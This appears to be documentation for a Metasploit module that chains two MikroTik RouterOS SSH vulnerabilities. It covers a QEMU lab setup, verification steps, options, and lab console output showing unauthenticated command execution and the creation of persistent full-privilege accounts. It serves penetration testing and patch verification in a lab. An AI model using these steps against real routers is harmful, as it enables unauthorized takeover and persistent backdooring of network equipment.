## Vulnerable Application

This module chains CVE-2026-67279 and CVE-2026-86060 to obtain an
unauthenticated, full-privilege MikroTik RouterOS CLI over SSH. It implements
the [pinned DigiProSec MikroTrick PoC][poc].
CVE-2026-67277 concerns the separate bandwidth-test service and is not used.

The CVE records identify RouterOS 6.0.0 through versions before 6.49.21,
7.0.0 through versions before 7.23.4, and 7.24 through versions before
7.24.2 as affected. MikroTik also lists 7.25beta3 as fixed. See the
[vendor bulletin](https://mikrotik.com/supportsec/september-2026-vulnerability/)
and [CERT Polska disclosure](https://cert.pl/en/posts/2026/09/vulnerabilities-in-mikrotik-routeros-actively-exploited/).
The module was tested against stock x86-64 CHR 7.23.3 and the 7.23.4 patched
control. RouterOS 6, other release branches, and physical RouterBOARD devices
have not been functionally tested.

The default SSH service is sufficient. No account or password is needed.
The check opens the exploited console and reads the RouterOS version. This
produces an SSH login-failure log entry for the crafted username `-2`.

The Execute action runs a native RouterOS command. The AddUser action
creates a persistent account in the built-in `full` group. Before sending
the account-creation command, it saves the credentials in a private local
recovery file and prints its path. Confirmed accounts are also recorded in
the credential database when it is available, with an untried SSH login
status. The module closes its SSH connection when the action finishes; it
does not create an interactive Metasploit session.

### QEMU lab

Install QEMU and download the official CHR RAW image. These commands create
an overlay, preserve the downloaded disk, and expose guest SSH on local port
2222. TCG was used for the successful test; KVM can also be selected on a
compatible host.

```sh
mkdir -p routeros-mikrotrick
cd routeros-mikrotrick
curl -fLO https://download.mikrotik.com/routeros/7.23.3/chr-7.23.3.img.zip
unzip chr-7.23.3.img.zip
qemu-img create -f qcow2 -F raw -b "$PWD/chr-7.23.3.img" chr-7.23.3.qcow2
qemu-system-x86_64 \
  -accel tcg,thread=multi -cpu max -m 512 -smp 1 \
  -object rng-random,id=rng0,filename=/dev/urandom \
  -device virtio-rng-pci,rng=rng0 \
  -drive file=chr-7.23.3.qcow2,format=qcow2,if=virtio \
  -netdev user,id=net0,hostfwd=tcp:127.0.0.1:2222-:22 \
  -device virtio-net-pci,netdev=net0 \
  -display none -serial mon:stdio
```

Log in on the serial console as `admin` with an empty initial password,
decline the license display, and set a new administrator password. CHR gets
its address through DHCP. Confirm the version with `/system resource print`
and the enabled SSH service with `/ip service print where name=ssh`.
For a patched control, repeat with the official 7.23.4 image, a separate
overlay, and a different forwarded port. See the
[CHR installation manual](https://manual.mikrotik.com/docs/getting-started/installation-and-upgrade/install/chr-installation/).

## Verification Steps

1. Start the 7.23.3 CHR lab above and confirm normal SSH authentication works.
2. Start `msfconsole` in the worktree containing this module.
3. Do: `use auxiliary/admin/networking/mikrotik_mikrotrick_ssh`.
4. Do: `set RHOST 127.0.0.1` and `set RPORT 2222`.
5. Do: `check`. It should report a vulnerable target and RouterOS version
   7.23.3 after executing the read-only command without credentials.
6. Do: `set CMD :put [/system resource get version]` and `run`. It should
   print the version returned by RouterOS.
7. Do: `set CMD /system` and `run`. Entering the RouterOS menu should complete
   without output or echoed terminal commands.
8. Do: `set AutoCheck false` and `run`. The module should establish its own
   console and again complete the menu command without output.
9. Do: `set ACTION AddUser`, optionally set `NEW_USERNAME` and `NEW_PASSWORD`,
   and `run`. It should print a private local recovery-file path before
   creating the full-privilege account, then report the credentials, removal
   command, and credential-database result. Verify a normal SSH login with
   those credentials.
10. Run the displayed `/user remove ...` command when finished. Running
    `AddUser` with an existing username must fail without replacing it.
11. Point the module at the patched 7.23.4 control and run `check`. It should
   report that RouterOS rejected the pre-authentication rekey.
12. Do: `run`. The module should reject the patched target even with
    AutoCheck disabled.
13. Set `SSHKnownHostsFile` to a file containing the vulnerable guest's
    trusted SSH host key and repeat its version command. It should succeed.
    A file containing a different key for that endpoint must instead produce
    an inconclusive check and a host-key verification error when run with
    AutoCheck disabled.

## Options

### CMD

The Execute action runs this native RouterOS command or script. Use a single
line, with semicolons between commands. Include `without-paging` in print
commands that may produce more than one terminal screen. The default prints
system-resource information. The module does not reverse changes made by the
supplied command.

### NEW_USERNAME

The AddUser action creates this account in the built-in `full` group. An
unset value generates a realistic username. Existing accounts are preserved;
choose another name if the requested account already exists.

An interrupted AddUser operation takes precedence over new account options.
The next run checks the saved username and random ownership comment. It
recovers a matching account, retries the same credentials if the account is
absent, or stops if an unrelated account now uses that name. Recovery records
are kept under the Framework configuration directory's `local/mikrotrick`
subdirectory with owner-only file permissions. This recovery history is
shared across workspaces. When a credential database is connected, a recovered
account is reported to the workspace selected for the current run.

### NEW_PASSWORD

The password for the new account. An unset value generates a random
24-character password. The module saves the credentials locally before
changing the router and reports separately whether the credential database
record was saved. The account remains present until explicitly removed with
the reported command, which matches both its name and ownership comment.

### ResolvePendingAccount

This advanced option defaults to `false`. After manually reconciling an
interrupted AddUser operation, set it to `true` and run the AddUser action to
mark the saved attempt resolved. This retains the recovery history and does
not create, change, or remove a router account. Set `AutoCheck false` when
resolving an attempt without connecting to the target. Return
`ResolvePendingAccount` to `false` before creating another account.

### SSHKnownHostsFile

An optional OpenSSH `known_hosts` file containing a trusted copy of the
router's SSH host key. When configured, unknown or mismatched keys cause the
connection to fail before authentication or command execution. Include the
forwarded port in the host entry when using a non-default SSH port. Obtain
or verify the key through a trusted administration path. When this option is
unset, the module retains the Framework SSH defaults, which do not verify
the server's host key.

### SSH_TIMEOUT

Maximum time in seconds for SSH setup and for each RouterOS command to
return its prompt. The default is 20 seconds. Increase it when the selected
command legitimately takes longer.

## Scenarios

The following console output was recorded on 2026-12-16 against official,
unmodified x86-64 CHR images running under QEMU 8.2.2 with TCG. The vulnerable
7.23.3 guest used forwarded SSH port 22273, and the patched 7.23.4 control used
port 22274. The host address and local paths have been sanitized, and account
passwords have been redacted. All temporary accounts were removed.

### RouterOS CHR 7.23.3 - command execution

```text
resource (/tmp/mikrotrick-review/retest.rc)> use auxiliary/admin/networking/mikrotik_mikrotrick_ssh
[*] Setting default action Execute - view all 2 actions with the show actions command
resource (/tmp/mikrotrick-review/retest.rc)> set VERBOSE true
VERBOSE => true
resource (/tmp/mikrotrick-review/retest.rc)> set RHOST 192.0.2.10
RHOST => 192.0.2.10
resource (/tmp/mikrotrick-review/retest.rc)> set RPORT 22273
RPORT => 22273
resource (/tmp/mikrotrick-review/retest.rc)> check
[+] 192.0.2.10:22273 - The target is vulnerable. Executed a RouterOS command without authentication; version 7.23.3
resource (/tmp/mikrotrick-review/retest.rc)> run
[*] Running module against 192.0.2.10
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. Executed a RouterOS command without authentication; version 7.23.3
[+] RouterOS command completed:
uptime: 6h25m39s
version: 7.23.3 (stable)
build-time: 2026-07-30 11:17:12
factory-software: 7.1
free-memory: 300.8MiB
total-memory: 512.0MiB
cpu: QEMU
cpu-count: 1
cpu-frequency: 2300MHz
cpu-load: 88%
free-hdd-space: 69.2MiB
total-hdd-space: 89.2MiB
write-sect-since-reboot: 2272
write-sect-total: 2272
architecture-name: x86_64
board-name: CHR QEMU Ubuntu 24.04 PC v2 (i440FX + PIIX, arch_caps fix, 1996)
platform: MikroTik
[*] Auxiliary module execution completed
resource (/tmp/mikrotrick-review/retest.rc)> set CMD /system
CMD => /system
resource (/tmp/mikrotrick-review/retest.rc)> run
[*] Running module against 192.0.2.10
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. Executed a RouterOS command without authentication; version 7.23.3
[+] RouterOS command completed without output
[*] Auxiliary module execution completed
resource (/tmp/mikrotrick-review/retest.rc)> set AutoCheck false
AutoCheck => false
resource (/tmp/mikrotrick-review/retest.rc)> run
[*] Running module against 192.0.2.10
[!] AutoCheck is disabled, proceeding with exploitation
[+] RouterOS command completed without output
[*] Auxiliary module execution completed
resource (/tmp/mikrotrick-review/retest.rc)> set CMD :put [/system resource get version]
CMD => :put [/system resource get version]
resource (/tmp/mikrotrick-review/retest.rc)> run
[*] Running module against 192.0.2.10
[!] AutoCheck is disabled, proceeding with exploitation
[+] RouterOS command completed:
7.23.3 (stable)
[*] Auxiliary module execution completed
```

### RouterOS CHR 7.23.3 - account creation and cleanup

```text
resource (/tmp/mikrotrick-review/retest.rc)> set AutoCheck true
AutoCheck => true
resource (/tmp/mikrotrick-review/retest.rc)> set ACTION AddUser
ACTION => AddUser
resource (/tmp/mikrotrick-review/retest.rc)> set NEW_USERNAME francisca.bailey
NEW_USERNAME => francisca.bailey
resource (/tmp/mikrotrick-review/retest.rc)> set NEW_PASSWORD [REDACTED]
NEW_PASSWORD => [REDACTED]
resource (/tmp/mikrotrick-review/retest.rc)> run
[*] Running module against 192.0.2.10
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. Executed a RouterOS command without authentication; version 7.23.3
[*] Account "francisca.bailey" recovery details: /tmp/mikrotrick-review/local/mikrotrick/cea99714a94200779f9417d3641d3dc630ab04365779353d1663f014f9228259.json
[*] Remove it when finished with: /user remove [find where name="francisca.bailey" and comment="bc1d787a01e44389fc4aec025f757ae9"]
[+] Created full-privilege RouterOS account "francisca.bailey" with password "[REDACTED]"
[*] Remove it when finished with: /user remove [find where name="francisca.bailey" and comment="bc1d787a01e44389fc4aec025f757ae9"]
[!] The credential database is inactive; account details are saved in /tmp/mikrotrick-review/local/mikrotrick/cea99714a94200779f9417d3641d3dc630ab04365779353d1663f014f9228259.json
[*] Auxiliary module execution completed
[*] resource (/tmp/mikrotrick-review/retest.rc)> Ruby Code (1251 bytes)
[*] Verifying ordinary SSH password authentication for "francisca.bailey"
[+] Authenticated SSH returned:
7.23.3 (stable)
full
resource (/tmp/mikrotrick-review/retest.rc)> run
[*] Running module against 192.0.2.10
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. Executed a RouterOS command without authentication; version 7.23.3
[*] Account "francisca.bailey" recovery details: /tmp/mikrotrick-review/local/mikrotrick/cea99714a94200779f9417d3641d3dc630ab04365779353d1663f014f9228259.json
[*] Remove it when finished with: /user remove [find where name="francisca.bailey" and comment="7a71e5e3cae866a45886737fbcf76cf2"]
[-] Auxiliary aborted due to failure: bad-config: The RouterOS account "francisca.bailey" already exists; select another NEW_USERNAME
[*] Auxiliary module execution completed
resource (/tmp/mikrotrick-review/retest.rc)> set ACTION Execute
ACTION => Execute
[*] resource (/tmp/mikrotrick-review/retest.rc)> Ruby Code (31 bytes)
resource (/tmp/mikrotrick-review/retest.rc)> run
[*] Running module against 192.0.2.10
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. Executed a RouterOS command without authentication; version 7.23.3
[+] RouterOS command completed without output
[*] Auxiliary module execution completed
resource (/tmp/mikrotrick-review/retest.rc)> set ACTION AddUser
ACTION => AddUser
resource (/tmp/mikrotrick-review/retest.rc)> set AutoCheck false
AutoCheck => false
resource (/tmp/mikrotrick-review/retest.rc)> run
[*] Running module against 192.0.2.10
[!] AutoCheck is disabled, proceeding with exploitation
[*] Account "francisca.bailey" recovery details: /tmp/mikrotrick-review/local/mikrotrick/cea99714a94200779f9417d3641d3dc630ab04365779353d1663f014f9228259.json
[*] Remove it when finished with: /user remove [find where name="francisca.bailey" and comment="58a898b82e90396cb1679ead2b3eff9a"]
[+] Created full-privilege RouterOS account "francisca.bailey" with password "[REDACTED]"
[*] Remove it when finished with: /user remove [find where name="francisca.bailey" and comment="58a898b82e90396cb1679ead2b3eff9a"]
[!] The credential database is inactive; account details are saved in /tmp/mikrotrick-review/local/mikrotrick/cea99714a94200779f9417d3641d3dc630ab04365779353d1663f014f9228259.json
[*] Auxiliary module execution completed
[*] resource (/tmp/mikrotrick-review/retest.rc)> Ruby Code (31 bytes)
[*] Verifying ordinary SSH password authentication for "francisca.bailey"
[+] Authenticated SSH returned:
7.23.3 (stable)
full
resource (/tmp/mikrotrick-review/retest.rc)> set ACTION Execute
ACTION => Execute
[*] resource (/tmp/mikrotrick-review/retest.rc)> Ruby Code (31 bytes)
resource (/tmp/mikrotrick-review/retest.rc)> run
[*] Running module against 192.0.2.10
[!] AutoCheck is disabled, proceeding with exploitation
[+] RouterOS command completed without output
[*] Auxiliary module execution completed
resource (/tmp/mikrotrick-review/retest.rc)> set CMD :put [:len [/user find where name="francisca.bailey"]]
CMD => :put [:len [/user find where name=francisca.bailey]]
resource (/tmp/mikrotrick-review/retest.rc)> run
[*] Running module against 192.0.2.10
[!] AutoCheck is disabled, proceeding with exploitation
[+] RouterOS command completed:
0
[*] Auxiliary module execution completed
```

### RouterOS CHR 7.23.4 - patched control

```text
resource (/tmp/mikrotrick-review/retest.rc)> set CMD :put [/system resource get version]
CMD => :put [/system resource get version]
resource (/tmp/mikrotrick-review/retest.rc)> check
[+] 192.0.2.10:22273 - The target is vulnerable. Executed a RouterOS command without authentication; version 7.23.3
resource (/tmp/mikrotrick-review/retest.rc)> set RPORT 22274
RPORT => 22274
resource (/tmp/mikrotrick-review/retest.rc)> run
[*] Running module against 192.0.2.10
[!] AutoCheck is disabled, proceeding with exploitation
[-] Auxiliary aborted due to failure: not-vulnerable: The RouterOS SSH exploit was rejected: RouterOS rejected the pre-authentication rekey: disconnected:  (2)
[*] Auxiliary module execution completed
resource (/tmp/mikrotrick-review/retest.rc)> set AutoCheck true
AutoCheck => true
resource (/tmp/mikrotrick-review/retest.rc)> check
[*] 192.0.2.10:22274 - The target is not exploitable. RouterOS rejected the pre-authentication rekey: disconnected:  (2)
resource (/tmp/mikrotrick-review/retest.rc)> run
[*] Running module against 192.0.2.10
[*] Running automatic check ("set AutoCheck false" to disable)
[-] Auxiliary aborted due to failure: not-vulnerable: The target is not exploitable. RouterOS rejected the pre-authentication rekey: disconnected:  (2) "set ForceExploit true" to override check result.
[*] Auxiliary module execution completed
```

### RouterOS CHR 7.23.3 - SSH host-key verification

```text
resource (/tmp/mikrotrick-review/retest.rc)> set RPORT 22273
RPORT => 22273
resource (/tmp/mikrotrick-review/retest.rc)> set SSHKnownHostsFile /tmp/mikrotrick-review/known_hosts
SSHKnownHostsFile => /tmp/mikrotrick-review/known_hosts
resource (/tmp/mikrotrick-review/retest.rc)> check
[+] 192.0.2.10:22273 - The target is vulnerable. Executed a RouterOS command without authentication; version 7.23.3
resource (/tmp/mikrotrick-review/retest.rc)> run
[*] Running module against 192.0.2.10
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. Executed a RouterOS command without authentication; version 7.23.3
[+] RouterOS command completed:
7.23.3 (stable)
[*] Auxiliary module execution completed
resource (/tmp/mikrotrick-review/retest.rc)> set SSHKnownHostsFile /tmp/mikrotrick-review/wrong_known_hosts
SSHKnownHostsFile => /tmp/mikrotrick-review/wrong_known_hosts
resource (/tmp/mikrotrick-review/retest.rc)> check
[*] 192.0.2.10:22273 - Cannot reliably check exploitability. Could not establish the RouterOS console: fingerprint SHA256:TDRyWPGeqKVWnQn6L3n2smut4LlFXJgxSgcfR6b7Ly0 does not match for "[192.0.2.10]:22273"
resource (/tmp/mikrotrick-review/retest.rc)> set AutoCheck false
AutoCheck => false
resource (/tmp/mikrotrick-review/retest.rc)> run
[*] Running module against 192.0.2.10
[!] AutoCheck is disabled, proceeding with exploitation
[-] Auxiliary aborted due to failure: bad-config: SSH host-key verification failed: fingerprint SHA256:TDRyWPGeqKVWnQn6L3n2smut4LlFXJgxSgcfR6b7Ly0 does not match for "[192.0.2.10]:22273"; verify SSHKnownHostsFile against a trusted copy of the router's key
[*] Auxiliary module execution completed
resource (/tmp/mikrotrick-review/retest.rc)> unset SSHKnownHostsFile
Unsetting SSHKnownHostsFile...
```

### RouterOS CHR 7.23.3 - interrupted account creation

The test harness discarded the client-side reply after the real RouterOS
account-creation command completed. The next module run recovered the same
account, and ordinary SSH authentication verified its credentials.

```text
[*] Testing recovery when RouterOS created the account but the client lost its reply
resource (/tmp/mikrotrick-review/recovery.rc)> run
[*] Running module against 192.0.2.10
[!] AutoCheck is disabled, proceeding with exploitation
[*] Account "scot_beier" recovery details: /tmp/mikrotrick-review/local/mikrotrick/cea99714a94200779f9417d3641d3dc630ab04365779353d1663f014f9228259.json
[*] Remove it when finished with: /user remove [find where name="scot_beier" and comment="226c0133a4e0b2a029426135704beb12"]
[!] Account creation is unconfirmed; the next AddUser run will reconcile "scot_beier" using /tmp/mikrotrick-review/local/mikrotrick/cea99714a94200779f9417d3641d3dc630ab04365779353d1663f014f9228259.json
[-] Auxiliary aborted due to failure: timeout-expired: The RouterOS SSH operation timed out; increase SSH_TIMEOUT if needed
[*] Auxiliary module execution completed
[*] resource (/tmp/mikrotrick-review/recovery.rc)> Ruby Code (205 bytes)
[+] The uncertain result retained its original credentials
resource (/tmp/mikrotrick-review/recovery.rc)> run
[*] Running module against 192.0.2.10
[!] AutoCheck is disabled, proceeding with exploitation
[*] Account "scot_beier" recovery details: /tmp/mikrotrick-review/local/mikrotrick/cea99714a94200779f9417d3641d3dc630ab04365779353d1663f014f9228259.json
[*] Remove it when finished with: /user remove [find where name="scot_beier" and comment="226c0133a4e0b2a029426135704beb12"]
[+] Recovered full-privilege RouterOS account "scot_beier" with password "[REDACTED]"
[*] Remove it when finished with: /user remove [find where name="scot_beier" and comment="226c0133a4e0b2a029426135704beb12"]
[!] The credential database is inactive; account details are saved in /tmp/mikrotrick-review/local/mikrotrick/cea99714a94200779f9417d3641d3dc630ab04365779353d1663f014f9228259.json
[*] Auxiliary module execution completed
[*] resource (/tmp/mikrotrick-review/recovery.rc)> Ruby Code (309 bytes)
[+] Ordinary SSH verified "scot_beier" in group full
[+] Confirmed account "scot_beier" was removed
```

### RouterOS CHR 7.23.3 - manual account reconciliation

The test harness changed the ownership comment on its own temporary account
to exercise the conflict path. After the module refused to claim the account,
the test explicitly resolved the saved attempt and removed the account using
its updated ownership comment.

```text
[*] Testing protection against a conflicting ownership comment
resource (/tmp/mikrotrick-review/recovery.rc)> run
[*] Running module against 192.0.2.10
[!] AutoCheck is disabled, proceeding with exploitation
[*] Account "tom_moore" recovery details: /tmp/mikrotrick-review/local/mikrotrick/cea99714a94200779f9417d3641d3dc630ab04365779353d1663f014f9228259.json
[*] Remove it when finished with: /user remove [find where name="tom_moore" and comment="c358f16cb4249c7f28c3e020314c36b6"]
[!] Account creation is unconfirmed; the next AddUser run will reconcile "tom_moore" using /tmp/mikrotrick-review/local/mikrotrick/cea99714a94200779f9417d3641d3dc630ab04365779353d1663f014f9228259.json
[-] Auxiliary aborted due to failure: timeout-expired: The RouterOS SSH operation timed out; increase SSH_TIMEOUT if needed
[*] Auxiliary module execution completed
[*] resource (/tmp/mikrotrick-review/recovery.rc)> Ruby Code (427 bytes)
[*] Changed the test account comment through the authorized RouterOS console
resource (/tmp/mikrotrick-review/recovery.rc)> run
[*] Running module against 192.0.2.10
[!] AutoCheck is disabled, proceeding with exploitation
[*] Account "tom_moore" recovery details: /tmp/mikrotrick-review/local/mikrotrick/cea99714a94200779f9417d3641d3dc630ab04365779353d1663f014f9228259.json
[*] Remove it when finished with: /user remove [find where name="tom_moore" and comment="c358f16cb4249c7f28c3e020314c36b6"]
[-] Auxiliary aborted due to failure: bad-config: The pending account name belongs to an account without the saved ownership marker; reconcile it manually, then run with ResolvePendingAccount true
[*] Auxiliary module execution completed
[*] resource (/tmp/mikrotrick-review/recovery.rc)> Ruby Code (182 bytes)
[+] The conflicting account was preserved and the attempt remains pending
resource (/tmp/mikrotrick-review/recovery.rc)> set ResolvePendingAccount true
ResolvePendingAccount => true
resource (/tmp/mikrotrick-review/recovery.rc)> run
[*] Running module against 192.0.2.10
[!] AutoCheck is disabled, proceeding with exploitation
[*] Marked account attempt "tom_moore" resolved; recovery details remain in /tmp/mikrotrick-review/local/mikrotrick/cea99714a94200779f9417d3641d3dc630ab04365779353d1663f014f9228259.json
[*] Auxiliary module execution completed
resource (/tmp/mikrotrick-review/recovery.rc)> set ResolvePendingAccount false
ResolvePendingAccount => false
[*] resource (/tmp/mikrotrick-review/recovery.rc)> Ruby Code (224 bytes)
[+] Confirmed account "tom_moore" was removed
```

[poc]: https://github.com/digiprosec/MicroTrick/blob/c6791b243ad89902ee270f9a96cfcb04bea9d432/poc_mikrotrick.py
